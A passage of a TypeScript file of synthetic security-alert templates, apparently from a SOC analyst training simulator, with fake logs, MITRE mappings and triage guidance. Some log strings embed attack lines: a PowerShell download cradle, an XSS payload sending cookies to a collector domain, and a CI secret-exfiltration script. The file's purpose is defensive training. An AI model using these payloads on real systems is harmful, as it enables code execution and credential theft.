      rawLog: `{"ts":"${logTs(1)}","kind":"Pod","verb":"create","pod":"${hex(6)}-debug","ns":"dev","sa":"deploy-bot","securityContext":{"privileged":true,"hostPID":true,"hostPath":"/"},"follow_up":["read /etc/shadow","connect /run/containerd/containerd.sock"],"node":"k8s-node-05","verdict":"escape_attempt"}`,
      mitreId: 'T1611', mitreName: 'Escape to Host', mitreTactic: 'Privilege Escalation',
      groundTruth: 'True Positive',
      triageGuide: 'Privileged pods with hostPath:/ are forbidden by policy. Whoever created it is either compromised or reckless. Delete the pod, audit the service account, and check what the runtime socket access could have granted.',
      why: 'Mounting the host root + accessing the container runtime socket gives full host takeover. Combined with a dev service account, this matches a compromised pipeline deploying an escape pod to pivot to node-level access.',
      actions: ['Delete/cordon the pod and drain the node', 'Revoke the deploy-bot service account token', 'Audit admission-controller bypass (why was this allowed?)', 'Check the node for persistence (cron, ssh keys)', 'Rotate node credentials'],
      enrichment: enrichmentFor('clean'),
    }),
  },
  {
    key: 'supply-chain', type: 'Supply Chain', source: 'SCA', severity: 'Medium', weight: 4,
    gen: (ctx) => ({
      type: 'Supply Chain', source: 'SCA', severity: 'Medium',
      title: 'Typosquatted package pulled into build',
      description: `Dependency scanner flagged package "reqeusts" (typosquat of "requests") added to a service's requirements.txt by commit ${hex(7)} and installed by CI. The package contains a post-install script that reads environment variables and POSTs them to ${dom(ctx)}.`,
      srcIP: int(ctx), dstIP: ext(ctx), srcPort: eport(), dstPort: 443, protocol: 'HTTPS',
      hostname: 'ci-runner-02', username: 'svc_cicd',
      rawLog: `{"scanner":"pypi-sca","pkg":"reqeusts==2.31.0","repo":"payments-api","commit":"${hex(7)}","author":"${user(ctx)}","install_script":"setup.py -> env_exfil('${dom(ctx)}')","secret_classes_env":["AWS_*","NPM_*","PYPI_*"],"cve":"none (malicious package)","blocked":false}`,
      mitreId: 'T1195.002', mitreName: 'Supply Chain Compromise: Compromise Software Supply Chain', mitreTactic: 'Initial Access',
      groundTruth: 'True Positive',
      triageGuide: 'A package that phones home with env vars is stealing CI secrets. Block the domain, purge the dependency, and treat every secret in that pipeline as leaked — rotate them all.',
      why: 'Typosquat + post-install env exfiltration is deliberate supply-chain theft. CI environments hold deploy keys and cloud credentials; stealing them grants attackers the pipeline (and the deployed estate).',
      actions: ['Remove the dependency + pin the legit package', 'Block the exfil domain at egress', 'Rotate ALL secrets exposed in that CI environment', 'Identify who/what introduced the commit (account compromise?)', 'Add registry allow-lists to CI'],
      enrichment: enrichmentFor('malicious'),
    }),
  },
  {
    key: 'insider-usb', type: 'Insider Threat', source: 'DLP', severity: 'High', weight: 4,
    gen: (ctx) => ({
      type: 'Insider Threat', source: 'DLP', severity: 'High',
      title: 'Employee mass-copying HR data to USB',
      description: `${user(ctx)} on ${wkst(ctx)} copied ${rr(400, 3000)} files classified "Employee PII" and "Salary Bands" to removable media (USB serial ${hex(10).toUpperCase()}) over ${rr(20, 90)} minutes. The employee resigned ${rr(1, 10)} days ago (termination pending).`,
      srcIP: int(ctx), dstIP: 'local-device', srcPort: null, dstPort: null, protocol: 'USB Mass Storage',
      hostname: wkst(ctx), username: user(ctx),
      rawLog: `{"ts":"${logTs(10)}","host":"${wkst(ctx)}","user":"${user(ctx)}","event":"usb_copy","device_serial":"${hex(10).toUpperCase()}","files":${rr(400, 3000)},"classifiers":["Employee_PII","Salary_Bands"],"bytes":${rr(200, 4000)}000000,"hr_context":"resignation_notice_${rr(1, 10)}d_ago","policy":"block_large_pii_copy","action":"logged"}`,
      mitreId: 'T1052.001', mitreName: 'Exfiltration Over Physical Medium: USB', mitreTactic: 'Exfiltration',
      groundTruth: 'True Positive',
      triageGuide: 'Insider cases need HR+legal involvement BEFORE confronting the employee. Confirm the resignation context with HR, quantify what left, and preserve endpoint evidence quietly.',
      why: 'Bulk PII to removable storage right after a resignation is the classic departing-employee data theft pattern. The response must be coordinated with HR/Legal to preserve both evidence and employment-law posture.',
      actions: ['Engage HR + legal BEFORE any user-facing action', 'Quantify exactly which files were copied', 'Recover or image the USB if possible', 'Restrict the account quietly; monitor ongoing access', 'Prepare evidence package for legal'],
      enrichment: enrichmentFor('clean'),
    }),
  },
  {
    key: 'priv-esc', type: 'Privilege Escalation', source: 'SIEM', severity: 'High', weight: 5,
    gen: (ctx) => ({
      type: 'Privilege Escalation', source: 'SIEM', severity: 'High',
      title: 'Unexpected sudo-to-root outside change window',
      description: `${user(ctx)} escalated to root on ${host(ctx)} via "sudo su -" at ${logTs(5).substring(11)}. No matching change ticket exists, the account has no root duties, and a new SSH authorized_key was added 4 minutes later.`,
      srcIP: int(ctx), dstIP: int(ctx), srcPort: eport(), dstPort: 22, protocol: 'SSH',
      hostname: host(ctx), username: user(ctx),
      rawLog: `${logTs(5)} sudo: ${user(ctx)} : TTY=pts/2 ; PWD=/tmp ; USER=root ; COMMAND=/bin/su -\n${logTs(4)} sshd: new authorized_key added for root from ${int(ctx)} (user=sshd)\n${logTs(3)} audit: PATH="/tmp/.x/${hex(6)}" exec="${hex(6)}" euid=0`,
      mitreId: 'T1548.003', mitreName: 'Abuse Elevation Control: Sudo and Sudo Caching', mitreTactic: 'Privilege Escalation',
      groundTruth: 'True Positive',
      triageGuide: 'The escalation itself is bad; the authorized_key added RIGHT AFTER is persistence. Check sudoers how the account got root, capture the /tmp/.x binary, and treat the host as compromised.',
      why: 'Root escalation with no ticket, followed immediately by a new root SSH key and execution from a hidden /tmp path, shows an attacker converting access into durable control of the host.',
      actions: ['Remove the rogue authorized_key', 'Capture /tmp/.x binary for analysis', 'Audit sudoers / group membership changes', 'Check auth logs: how did the account first log in?', 'Consider host rebuild if persistence is extensive'],
      enrichment: enrichmentFor('clean'),
    }),
  },
  {
    key: 'oauth-abuse', type: 'Account Compromise', source: 'IAM', severity: 'Medium', weight: 4,
    gen: (ctx) => ({
      type: 'Account Compromise', source: 'IAM', severity: 'Medium',
      title: 'Illicit OAuth consent — mail-forwarding app granted',
      description: `${user(ctx)} granted OAuth consent to app " productivity-suite-sync " requesting Mail.Read, Mail.Send and Contacts.Read. Publisher domain is ${rr(1, 9)} days old; the consent happened 3 minutes after a phishing URL block on the same user.`,
      srcIP: int(ctx), dstIP: ext(ctx), srcPort: eport(), dstPort: 443, protocol: 'HTTPS',
      hostname: 'azure-ad / SSO', username: user(ctx),
      rawLog: `{"ts":"${logTs(3)}","event":"oauth_consent","user":"${user(ctx)}","app":"productivity-suite-sync","publisher_domain_age_days":${rr(1, 9)},"scopes":["Mail.Read","Mail.Send","Contacts.Read"],"admin_consent":false,"correlated_phish_block":"${logTs(6)}"}`,
      mitreId: 'T1528', mitreName: 'Steal Application Access Token', mitreTactic: 'Credential Access',
      groundTruth: 'True Positive',
      triageGuide: 'The phishing-block correlation is the story: user was phished, then "consented" to a malicious app. The app token survives password resets! Revoke the OAuth grant, not just the session.',
      why: 'OAuth illicit-consent grants attackers a persistent mailbox hook that password resets and MFA do not interrupt, because the app keeps its own valid token. The correlation with a phish on the same user confirms the attack path.',
      actions: ['Revoke the OAuth grant for the app tenant-wide', 'Search mail for forwarding rules created by the app', 'Block the app\'s publisher domain', 'Reset the user\'s credentials + sessions', 'Educate the user on consent screens'],
      enrichment: enrichmentFor('phishing'),
    }),
  },
]

// ============================================================
// v10 EXPANDED CATALOGUE — remaining categories:
// BEC, spoofing, MFA fatigue, suspicious PowerShell, persistence
// (task / autorun / rogue account), XSS, API abuse, cloud login,
// public storage, mass download, insider privilege misuse
// ============================================================
const CATALOGUE_TEMPLATES: AlertTemplate[] = [
  {
    key: 'bec', type: 'BEC', source: 'Email Gateway', severity: 'High', weight: 5,
    gen: (ctx) => ({
      type: 'BEC', source: 'Email Gateway', severity: 'High',
      title: 'Business Email Compromise — CEO display-name spoof requesting wire transfer',
      description: 'Gateway flagged a display-name spoof of the CEO ("Jonathan Frasier") sent from the look-alike domain corp-ceo.net to finance staff. No malware — pure social engineering with urgent wire instructions and a reply-to address on a consumer mail provider. Text-only BEC defeats attachment sandboxing; detection relies on display-name and reply-to analysis.',
      srcIP: ext(ctx), dstIP: '10.0.1.5', srcPort: 587, dstPort: 25, protocol: 'SMTP',
      hostname: 'mail-gateway', username: user(ctx),
      rawLog: `ts=${logTs(6)} from="Jonathan Frasier (CEO) <j.frasier@corp-ceo.net>" reply_to="payments.urgent@proton.me" recipients=2 subject="URGENT: Process this wire before 3PM — confidential" display_name_spoof="CEO (real: j.frasier@corp.example)" lookalike_distance=0.11 spf=fail dkim=none dmarc=fail delivery_status="delivered" threatcat="bec"`,
      mitreId: 'T1534', mitreName: 'Internal Spearphishing', mitreTactic: 'Lateral Movement',
      groundTruth: 'True Positive',
      triageGuide: 'No payload to detonate — the attack IS the message. Verify the display-name spoof and reply-to mismatch, confirm who received it, and make sure finance does NOT process the payment. This is a fraud-prevention case as much as a security one.',
      why: 'A look-alike domain (0.11 edit distance from corp.example) spoofing an executive, with a reply-to on a consumer provider and failed authentication, is the canonical BEC pattern. Wire fraud losses are irreversible — urgency pressure ("before 3PM") is the manipulation tell.',
      actions: ['Contact finance recipients by phone — confirm NO payment was processed', 'Purge the message from all mailboxes', 'Block corp-ceo.net and the reply-to address', 'Alert finance team about executive-impersonation pattern', 'Verify the real CEO did not send it (out-of-band check)'],
      enrichment: enrichmentFor('phishing'),
    }),
  },
  {
    key: 'email-spoofing', type: 'Spoofing', source: 'Email Gateway', severity: 'Medium', weight: 5,
    gen: (ctx) => ({
      type: 'Spoofing', source: 'Email Gateway', severity: 'Medium',
      title: 'Domain spoofing — SPF-fail messages impersonating IT support',
      description: `Gateway rejected-and-quarantined ${rr(6, 14)} messages spoofing the IT support identity (it-support@ look-alike of ${dom(ctx)}) claiming mailbox quota issues. One user RELEASED a quarantined message from quarantine digest — that message now sits in an inbox. Authentication: SPF fail, DKIM none, DMARC fail (p=none policy — spoofing not enforced).`,
      srcIP: ext(ctx), dstIP: '10.0.1.5', srcPort: 587, dstPort: 25, protocol: 'SMTP',
      hostname: 'mail-gateway', username: user(ctx),
      rawLog: `ts=${logTs(5)} spf=fail dkim=none dmarc=fail policy=p=none from="it-support@${dom(ctx)}" volume=${rr(6, 14)} action=quarantine released_by="${user(ctx)}@corp.example" released_count=1 lookalike_domain="registered ${rr(2, 20)} days ago"`,
      mitreId: 'T1656', mitreName: 'Impersonation', mitreTactic: 'Initial Access',
      groundTruth: 'True Positive',
      triageGuide: 'The gateway did its job — the risk is the user RELEASE of the quarantined message. Find what the released message asks for (link? credential request?) and act on that specific user. Also flag the DMARC p=none policy gap.',
      why: 'A freshly registered look-alike domain with failed authentication is hostile infrastructure. The p=none DMARC policy means spoofed mail is flagged but NOT rejected — the one released message is now a live phishing attempt in an inbox.',
      actions: ['Delete the released message from the user mailbox', 'Confirm the user did not click/submit anything (proxy check)', 'Block the look-alike domain at gateway + DNS', 'Raise DMARC policy to p=quarantine → p=reject', 'Pre-populate quarantine digest warnings for users'],
      enrichment: enrichmentFor('phishing'),
    }),
  },
  {
    key: 'mfa-fatigue', type: 'MFA Fatigue', source: 'IAM', severity: 'Medium', weight: 5,
    gen: (ctx) => {
      const geo = pick(['Moscow, RU', 'Lagos, NG', 'Hanoi, VN'])
      return {
      type: 'MFA Fatigue', source: 'IAM', severity: 'Medium',
      title: 'MFA push bombing — 8 push requests, 7 denied then approval',
      description: `Identity provider flagged MFA push fatigue against ${user(ctx)}: 8 authenticator pushes in 4 minutes from ${geo}-based sessions using a CORRECT password. The user denied 7 pushes, then approved the 8th — likely to stop the harassment. The attacker now has an authenticated session.`,
      srcIP: ext(ctx), dstIP: int(ctx), srcPort: eport(), dstPort: 443, protocol: 'HTTPS',
      hostname: 'azure-ad / SSO', username: user(ctx),
      rawLog: `{"ts":"${logTs(1)}","event":"mfa_fatigue_detected","user":"${user(ctx)}","pushes":8,"window_minutes":4,"denied":7,"approved":"8th push","password_correct":true,"src":"${ext(ctx)}","risk":"high","pattern":"push_bombing_then_success"}`,
      mitreId: 'T1621', mitreName: 'Multi-Factor Authentication Request Generation', mitreTactic: 'Credential Access',
      groundTruth: 'True Positive',
      triageGuide: 'The password being CORRECT means a credential leak; the approval means the session is compromised. Revoke sessions before resetting, and ask the user what they saw — their report matters for the incident record.',
      why: 'MFA fatigue succeeds because users approve pushes to make them stop. Seven denials followed by an approval within 4 minutes is not a user changing their mind — it is coercion. The 8th approval hands the attacker a valid session token.',
      actions: ['Revoke all sessions + refresh tokens for the user', 'Force password reset (password is leaked)', 'Interview the user: did they approve? what device prompts showed?', 'Investigate how the password leaked (credential dump check)', 'Consider number-matching MFA for the tenant'],
      enrichment: enrichmentFor('malicious', { srcGeo: geo }),
      }
    },
  },
  {
    key: 'suspicious-powershell', type: 'Suspicious PowerShell', source: 'EDR', severity: 'High', weight: 6,
    gen: (ctx) => ({
      type: 'Suspicious PowerShell', source: 'EDR', severity: 'High',
      title: 'Encoded PowerShell spawned by Office document',
      description: `EDR script-block logging captured an encoded (-enc) PowerShell payload spawned by WINWORD.EXE on ${wkst(ctx)} under user ${user(ctx)}. The decoded script performs AD group enumeration and a staged download. AMSI was tampered with in 1 of 3 executions.`,
      srcIP: int(ctx), dstIP: ext(ctx), srcPort: eport(), dstPort: 443, protocol: 'HTTPS',
      hostname: wkst(ctx), username: user(ctx),
      rawLog: `ts=${logTs(3)} edr host=${wkst(ctx)} user=${user(ctx)} parent=WINWORD.EXE proc=powershell.exe cmdline="powershell -nop -w hidden -enc SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQ..." decoded="IEX(New-Object Net.WebClient).DownloadString('hxxps://${dom(ctx)}/st.ps1'); net group 'Domain Admins' /domain" amsi_tamper=1/3 scriptblock_id=${hex(8)}`,
      mitreId: 'T1059.001', mitreName: 'PowerShell', mitreTactic: 'Execution',
      groundTruth: 'True Positive',
      triageGuide: 'Office → PowerShell with encoding is a classic malicious chain. Decode + sandbox the script, block the download URL, and hunt the scriptblock hash estate-wide. Check whether the second stage landed.',
      why: 'Legitimate Office automation does not spawn hidden encoded PowerShell. The decoded content (IEX download cradle + AD enumeration) is offensive tooling; the AMSI tamper attempt shows deliberate evasion.',
      actions: ['Isolate the workstation via EDR (keep running for memory)', 'Block the download URL + domain at proxy/DNS', 'Hunt the scriptblock hash across the estate', 'Reset credentials of the logged-in user', 'Review Office macro policy — why did the document run?'],
      enrichment: enrichmentFor('c2'),
    }),
  },
  {
    key: 'persistence-sched-task', type: 'Persistence', source: 'EDR', severity: 'High', weight: 4,
    gen: (ctx) => ({
      type: 'Persistence', source: 'EDR', severity: 'High',
      title: 'Scheduled task created by unsigned binary in user-writable path',
      description: `EDR flagged creation of scheduled task "\\Updates\\SysTrim" on ${wkst(ctx)} executing an unsigned binary from a user-writable path every 15 minutes. The creating process chain traces back to a script host, not software deployment. No matching change ticket exists.`,
      srcIP: int(ctx), dstIP: '10.0.1.15', srcPort: null, dstPort: null, protocol: 'LOCAL',
      hostname: wkst(ctx), username: user(ctx),
      rawLog: `ts=${logTs(2)} edr host=${wkst(ctx)} event=scheduled_task_created task="\\Updates\\SysTrim" action="C:\\Users\\${user(ctx)}\\AppData\\Roaming\\SysTrim\\updater.exe" trigger="every 15m" creator="${user(ctx)}" signed=false path_writable=user creator_chain="cscript.exe → schtasks.exe" change_ticket=NONE hash=${hex(64)}`,
      mitreId: 'T1053.005', mitreName: 'Scheduled Task/Job: Scheduled Task', mitreTactic: 'Persistence',
      groundTruth: 'True Positive',
      triageGuide: 'Three red flags compound: unsigned binary, user-writable path, no change ticket. Sandbox the binary, check C2 callbacks from the host, then hunt the task name and binary hash across the estate.',
      why: 'Scheduled tasks survive reboots and run with the creator\u2019s privileges — ideal persistence. Software deployment uses SYSTEM paths and signed binaries with change records; an unsigned user-path binary on a 15-minute trigger is attacker infrastructure.',
      actions: ['Disable (not delete) the task — preserve forensic state', 'Sandbox + hash the binary; block the hash', 'Isolate host if binary shows C2 behavior', 'Estate-hunt: same task name + binary hash everywhere', 'Identify the creator process chain origin'],
      enrichment: enrichmentFor('malicious'),
    }),
  },
  {
    key: 'registry-autorun', type: 'Persistence', source: 'EDR', severity: 'Medium', weight: 4,
    gen: (ctx) => ({
      type: 'Persistence', source: 'EDR', severity: 'Medium',
      title: 'New HKCU Run key pointing to user-writable executable',
      description: `EDR detected a new autorun value "OneDriveSyncUpdate" under HKCU Run on ${wkst(ctx)} pointing to an executable in AppData. The binary is unsigned, has 1-day prevalence (virgin hash), and mimics the naming of legitimate OneDrive components. No prior alerts on this host.`,
      srcIP: int(ctx), dstIP: '10.0.1.15', srcPort: null, dstPort: null, protocol: 'LOCAL',
      hostname: wkst(ctx), username: user(ctx),
      rawLog: `ts=${logTs(2)} edr host=${wkst(ctx)} event=registry_runkey_add key="HKCU\\Software\\Microsoft\\Windows\\CurrentVersion\\Run" value="OneDriveSyncUpdate" data="C:\\Users\\${user(ctx)}\\AppData\\Roaming\\Microsoft\\Sync\\onedrivesync.exe" signed=false prevalence=1day hash=${hex(64)} impersonates="Microsoft OneDrive"`,
      mitreId: 'T1547.001', mitreName: 'Registry Run Keys / Startup Folder', mitreTactic: 'Persistence',
      groundTruth: 'True Positive',
      triageGuide: 'Run-key masquerading as OneDrive is a known TTP. The virgin hash plus user-writable install path tips this to malicious — but verify: compare the binary against the real OneDrive path (C:\\Program Files\\Microsoft OneDrive) and check for delivery-vector alerts.',
      why: 'Legitimate OneDrive NEVER autostarts from AppData via HKCU. Virgin prevalence (hash seen nowhere before) plus a mimicking name is deliberate masquerading — T1036 — layered on T1547.001 persistence.',
      actions: ['Sandbox the binary; extract C2 config', 'Remove the Run key + binary AFTER evidence capture', 'Hunt the hash + value name estate-wide', 'Trace the delivery vector (this host had no prior alerts)', 'Block C2 infrastructure extracted from config'],
      enrichment: enrichmentFor('malicious'),
    }),
  },
  {
    key: 'rogue-account', type: 'Persistence', source: 'SIEM', severity: 'High', weight: 3,
    gen: (ctx) => ({
      type: 'Persistence', source: 'SIEM', severity: 'High',
      title: 'Admin account created outside change process on domain controller',
      description: `Event 4720: account "svc_helper2" created on dc-01 and added to "Domain Admins" (4728) within 90 seconds, by ${user(ctx)} — from a workstation, outside the PAM workflow. No change ticket matches. The account is excluded from MFA via a modified conditional-access rule.`,
      srcIP: int(ctx), dstIP: '10.0.1.10', srcPort: eport(), dstPort: 88, protocol: 'Kerberos',
      hostname: 'dc-01', username: user(ctx),
      rawLog: `ts=${logTs(1)} event=4720 sam="svc_helper2" by="${user(ctx)}" src=${int(ctx)} | event=4728 group="Domain Admins" member="svc_helper2" delay=87s | ca_policy_modified="exclude svc_helper2 from MFA" change_ticket=NONE tiering=violated(workstation→DC)`,
      mitreId: 'T1136.002', mitreName: 'Create Account: Domain Account', mitreTactic: 'Persistence',
      groundTruth: 'True Positive',
      triageGuide: 'This is post-compromise persistence on the domain itself. Freeze the account, preserve the DC logs, and treat the CREATING account as compromised too. Check what the new account has already done.',
      why: 'Workstation → DC tiering violation plus self-service admin creation plus MFA self-exclusion is the textbook attacker persistence trifecta. Even one element alone warrants investigation; all three confirm hostile control of the identity plane.',
      actions: ['Disable svc_helper2 — do NOT delete (preserve artifacts)', 'Audit all actions taken by svc_helper2 since creation', 'Treat the creating account as compromised — reset + revoke', 'Restore the CA policy change (re-enable MFA scope)', 'Check for other out-of-band accounts created this month'],
      enrichment: enrichmentFor('clean'),
    }),
  },
  {
    key: 'xss', type: 'XSS', source: 'WAF', severity: 'Medium', weight: 5,
    gen: (ctx) => ({
      type: 'XSS', source: 'WAF', severity: 'Medium',
      title: 'Reflected XSS probes against public web application',
      description: `WAF blocked ${rr(15, 60)} reflected-XSS probes against the search and profile endpoints of prod-web-01. Payloads test script injection and event-handler abuse. All requests blocked at the edge; no stored-XSS patterns observed — but 3 requests got HTTP 200 on a probe that normally returns 400, worth verifying.`,
      srcIP: ext(ctx), dstIP: '10.0.1.15', srcPort: eport(), dstPort: 443, protocol: 'HTTPS',
      hostname: 'prod-web-01', username: 'anonymous',
      rawLog: `ts=${logTs(2)} waf=BLOCK src=${ext(ctx)} req="GET /search?q=<script>fetch('hxxps://${dom(ctx)}/c?c='+document.cookie)</script>" rule=941100 | count=${rr(15, 60)} endpoints="/search,/profile" anomaly="3x HTTP 200 on 941100 probe" ua="Mozilla/5.0 (X11; Linux x86_64) BurpSuite"`,
      mitreId: 'T1059.007', mitreName: 'Command and Scripting Interpreter: JavaScript', mitreTactic: 'Execution',
      groundTruth: 'True Positive',
      triageGuide: 'Blocked probes are usually recon, but the 3 HTTP-200 anomalies need verification — a 200 on a malformed probe can mean the input hit a different code path. Check response bodies for reflected payloads and any session-theft callbacks.',
      why: 'Mass XSS probing is reconnaissance for session hijacking — the payload exfiltrates cookies to an attacker collector. Anomalous 200 responses break the "blocked = safe" assumption and require body-level verification, not just rule-match counting.',
      actions: ['Verify the 3 anomalous responses (body reflection check)', 'Review access logs for /c?c= callbacks to the collector domain', 'Block the source + collector domain', 'Confirm output-encoding coverage on search/profile endpoints', 'Add CSP header if absent'],
      enrichment: enrichmentFor('clean'),
    }),
  },
  {
    key: 'api-abuse', type: 'API Abuse', source: 'WAF', severity: 'Medium', weight: 4,
    gen: (ctx) => ({
      type: 'API Abuse', source: 'WAF', severity: 'Medium',
      title: 'Credential-stuffing pattern on public API — high 401 rate',
      description: `API gateway flagged ${rr(2, 8) * 1000}+ requests/hour against /api/v2/auth/login from rotating residential IPs, with a 34% 401 rate and 66% of usernames attempting multiple passwords. Pattern matches credential stuffing with a breach list — 12 accounts show successful logins from the same ASN mid-campaign.`,
      srcIP: ext(ctx), dstIP: '10.0.1.15', srcPort: eport(), dstPort: 443, protocol: 'HTTPS',
      hostname: 'api-gateway-01', username: 'multiple',
      rawLog: `ts=${logTs(2)} apigw rate=high src_asn="AS${rr(10000, 65000)} residential-proxy" endpoint=/api/v2/auth/login rpm=${rr(120, 400)} err401_pct=34 distinct_users=${rr(400, 900)} multi_password_users_pct=66 successes_mid_campaign=12 ua="python-requests/2.31" breach_list_pattern=true`,
      mitreId: 'T1110.004', mitreName: 'Brute Force: Credential Stuffing', mitreTactic: 'Credential Access',
      groundTruth: 'True Positive',
      triageGuide: 'The 12 mid-campaign successes are the incident — everything else is noise. Force reset + revoke sessions for those 12, then apply rate limiting and breached-password protection.',
      why: 'Credential stuffing re-uses breached passwords; per-account lockouts do not stop distributed low-rate attempts. The successes prove the breach list intersects your user base — those accounts are compromised regardless of the campaign noise.',
      actions: ['Force reset + revoke sessions for the 12 successful accounts', 'Apply per-IP + per-account rate limits on the auth endpoint', 'Enable breached-password detection', 'Block the abusive ASN range', 'Notify affected users per policy'],
      enrichment: enrichmentFor('malicious'),
    }),
  },
  {
    key: 'cloud-suspicious-login', type: 'Cloud Compromise', source: 'CloudTrail', severity: 'High', weight: 4,
    gen: (ctx) => {
      const geo = pick(['Moscow, RU', 'Lagos, NG', 'Hanoi, VN'])
      return {
      type: 'Cloud Compromise', source: 'CloudTrail', severity: 'High',
      title: 'Cloud console login from new country without MFA',
      description: `ConsoleLogin for corp-admin succeeded from ${geo} — a location with zero 90-day history — WITHOUT MFA (session followed a fresh CreateAccessKey the previous day). Within 10 minutes the session created another access key and attached AdministratorAccess to a monitoring role. Pattern: takeover + persistence + escalation.`,
      srcIP: ext(ctx), dstIP: '10.0.1.15', srcPort: eport(), dstPort: 443, protocol: 'HTTPS',
      hostname: 'aws-console', username: 'corp-admin',
      rawLog: `{"ts":"${logTs(1)}","event":"ConsoleLogin","user":"corp-admin","src":"${ext(ctx)}","geo":"${geo}","mfa":"none","prior":"CreateAccessKey -1d","sequence":["ConsoleLogin","CreateAccessKey(corp-admin)","AttachUserPolicy(AdministratorAccess→new-relic-monitor)"],"risk":"critical"}`,
      mitreId: 'T1078.004', mitreName: 'Valid Accounts: Cloud Accounts', mitreTactic: 'Defense Evasion',
      groundTruth: 'True Positive',
      triageGuide: 'Cloud takeover with admin rights moves fast. Disable the keys, revoke sessions, audit EVERYTHING the session touched (especially role assumptions and data-plane reads), and check whether the monitoring role was used to reach data.',
      why: 'A new-geo login without MFA followed by self-minted keys and privilege escalation is not anomalous-but-benign — it is the standard cloud takeover playbook. Each step (key creation, policy attach) is attacker persistence that survives password resets.',
      actions: ['Disable corp-admin access keys + revoke sessions', 'Delete keys/policies the session created', 'CloudTrail-hunt all API calls by the session', 'Re-enable MFA enforcement on the account', 'Check for data access via assumed roles'],
      enrichment: enrichmentFor('malicious', { srcGeo: geo }),
      }
    },
  },
  {
    key: 'public-storage', type: 'Cloud Exposure', source: 'CSPM', severity: 'High', weight: 3,
    gen: (ctx) => ({
      type: 'Cloud Exposure', source: 'CSPM', severity: 'High',
      title: 'Storage bucket ACL changed to public-read — PII exposure',
      description: 'CSPM detected PutBucketAcl granting public-read on prod-data-lake/crm-exports/ containing 1.2M customer records (names, emails, phone numbers, purchase history). Change made by a deploy pipeline identity. External ListObjects activity observed from unauthenticated principals within the hour.',
      srcIP: '10.0.3.100', dstIP: '10.0.1.15', srcPort: eport(), dstPort: 443, protocol: 'HTTPS',
      hostname: 's3-prod-data-lake', username: 'ci-deploy',
      rawLog: `{"ts":"${logTs(1)}","event":"PutBucketAcl","bucket":"prod-data-lake","prefix":"crm-exports/","grantee":"AllUsers","permission":"READ","by":"ci-deploy (pipeline role)","records":"1.2M PII","external_list_requests":${rr(3, 40)},"stack":"terraform apply v2.14.0"}`,
      mitreId: 'T1530', mitreName: 'Data from Cloud Storage Object', mitreTactic: 'Collection',
      groundTruth: 'True Positive',
      triageGuide: 'Exposure + external enumeration = probable collection. Revoke the ACL FIRST (stop the bleeding), then determine exactly what external principals downloaded, and notify per breach-notification obligations if PII left.',
      why: 'Public ACL on a PII bucket converts a configuration mistake into a reportable data breach the moment external actors enumerate it. The observed ListObjects from unauthenticated principals means exposure was discovered — assume collection until access logs prove otherwise.',
      actions: ['Revert bucket ACL to private IMMEDIATELY', 'Pull access logs: list every external GET since the ACL change', 'Determine the pipeline misconfiguration (IaC diff review)', 'Engage legal/compliance for breach-notification assessment', 'Enable block-public-access at account level'],
      enrichment: enrichmentFor('clean'),
    }),
  },
  {
    key: 'mass-download', type: 'Data Security', source: 'DLP', severity: 'Medium', weight: 4,
    gen: (ctx) => ({
      type: 'Data Security', source: 'DLP', severity: 'Medium',
      title: 'Unusual bulk download from file server — 30x baseline',
      description: `DLP flagged ${user(ctx)} on ${wkst(ctx)} downloading ${rr(3, 12)} GB from \\\\file-server-01\\Finance — ${rr(25, 40)}x the user's 30-day baseline. Content mix: payroll exports and M&A drafts (CONFIDENTIAL). Destination: local disk, then a compressed archive upload to an uncategorized cloud host. No HR/role-change signal — investigate before judging.`,
      srcIP: int(ctx), dstIP: ext(ctx), srcPort: eport(), dstPort: 443, protocol: 'HTTPS',
      hostname: wkst(ctx), username: user(ctx),
      rawLog: `ts=${logTs(2)} dlp host=${wkst(ctx)} user=${user(ctx)} action=download src_share="\\\\file-server-01\\Finance" volume=${rr(3, 12)}GB baseline_multiple=${rr(25, 40)} content="payroll,MA-drafts" class=CONFIDENTIAL stage2="archive → upload to uncategorized host" hr_signal=none policy=DATA-EXFIL-VOL mode=monitor`,
      mitreId: 'T1213', mitreName: 'Data from Information Repositories', mitreTactic: 'Collection',
      groundTruth: 'True Positive',
      triageGuide: 'Volume alone can be legitimate (year-end processing) — the two-stage pattern (copy → archive → external upload) is what makes this suspicious. Verify the destination reputation and the business justification BEFORE engaging HR.',
      why: 'The second stage — archiving then uploading to an uncategorized external host — has no legitimate business pattern. DLP monitor mode did not block, so the data may already be gone; the investigation window is NOW.',
      actions: ['Reputation-check the upload destination; pull the upload record', 'Verify business justification with the user\u2019s manager (no accusation)', 'Determine exact files in the archive (DLP content inspection)', 'Preserve endpoint evidence before user is contacted', 'If unjustified: engage HR/Legal per insider playbook'],
      enrichment: enrichmentFor('clean'),
    }),
  },
  {
    key: 'insider-privilege', type: 'Insider Threat', source: 'UEBA', severity: 'Medium', weight: 3,
    gen: (ctx) => ({
      type: 'Insider Threat', source: 'UEBA', severity: 'Medium',
      title: 'Self-granted privileged group membership outside change process',
      description: `UEBA correlated: ${user(ctx)} added themselves to "Domain Admins" from a workstation (tiering violation), then accessed 3 finance shares never before touched in their 18-month history. No change ticket, no approval workflow entry, no on-call justification. HR signal check pending via SOC manager.`,
      srcIP: int(ctx), dstIP: '10.0.1.10', srcPort: eport(), dstPort: 88, protocol: 'Kerberos',
      hostname: 'dc-01', username: user(ctx),
      rawLog: `ts=${logTs(1)} event=4728 group="Domain Admins" member="${user(ctx)}" by="${user(ctx)}" src=${int(ctx)} tiering=violated | share_access=["\\\\fs01\\Finance\\Payroll","\\\\fs01\\Finance\\MA-2026","\\\\fs01\\Finance\\Board"] first_touch=true(18mo history) change_ticket=NONE approval=NONE`,
      mitreId: 'T1078.002', mitreName: 'Valid Accounts: Domain Accounts', mitreTactic: 'Defense Evasion',
      groundTruth: 'True Positive',
      triageGuide: 'Self-elevation + first-touch access to sensitive shares is either an insider incident or a admin shortcut that violates process. Do NOT confront the user. Coordinate with HR via the SOC manager and preserve evidence first.',
      why: 'Legitimate admin changes go through PAM/change workflow. Self-granted Domain Admin with immediate access to payroll and M&A data matches insider collection behavior — and even if innocent, the evidence must be preserved before the user can clean up.',
      actions: ['Preserve evidence: EDR, AD audit logs, file-share access (chain of custody)', 'Notify SOC manager → HR/Legal coordination (do NOT confront)', 'Remove the group membership AFTER evidence capture', 'Review what was accessed/copied from the 3 shares', 'Check for USB/cloud transfers in the same window'],
      enrichment: enrichmentFor('clean'),
    }),
  },
]

// ============================================================
// FALSE POSITIVES & BENIGN TRUE POSITIVES (learning curveballs)
// ============================================================
const NOISE_TEMPLATES: AlertTemplate[] = [
  {
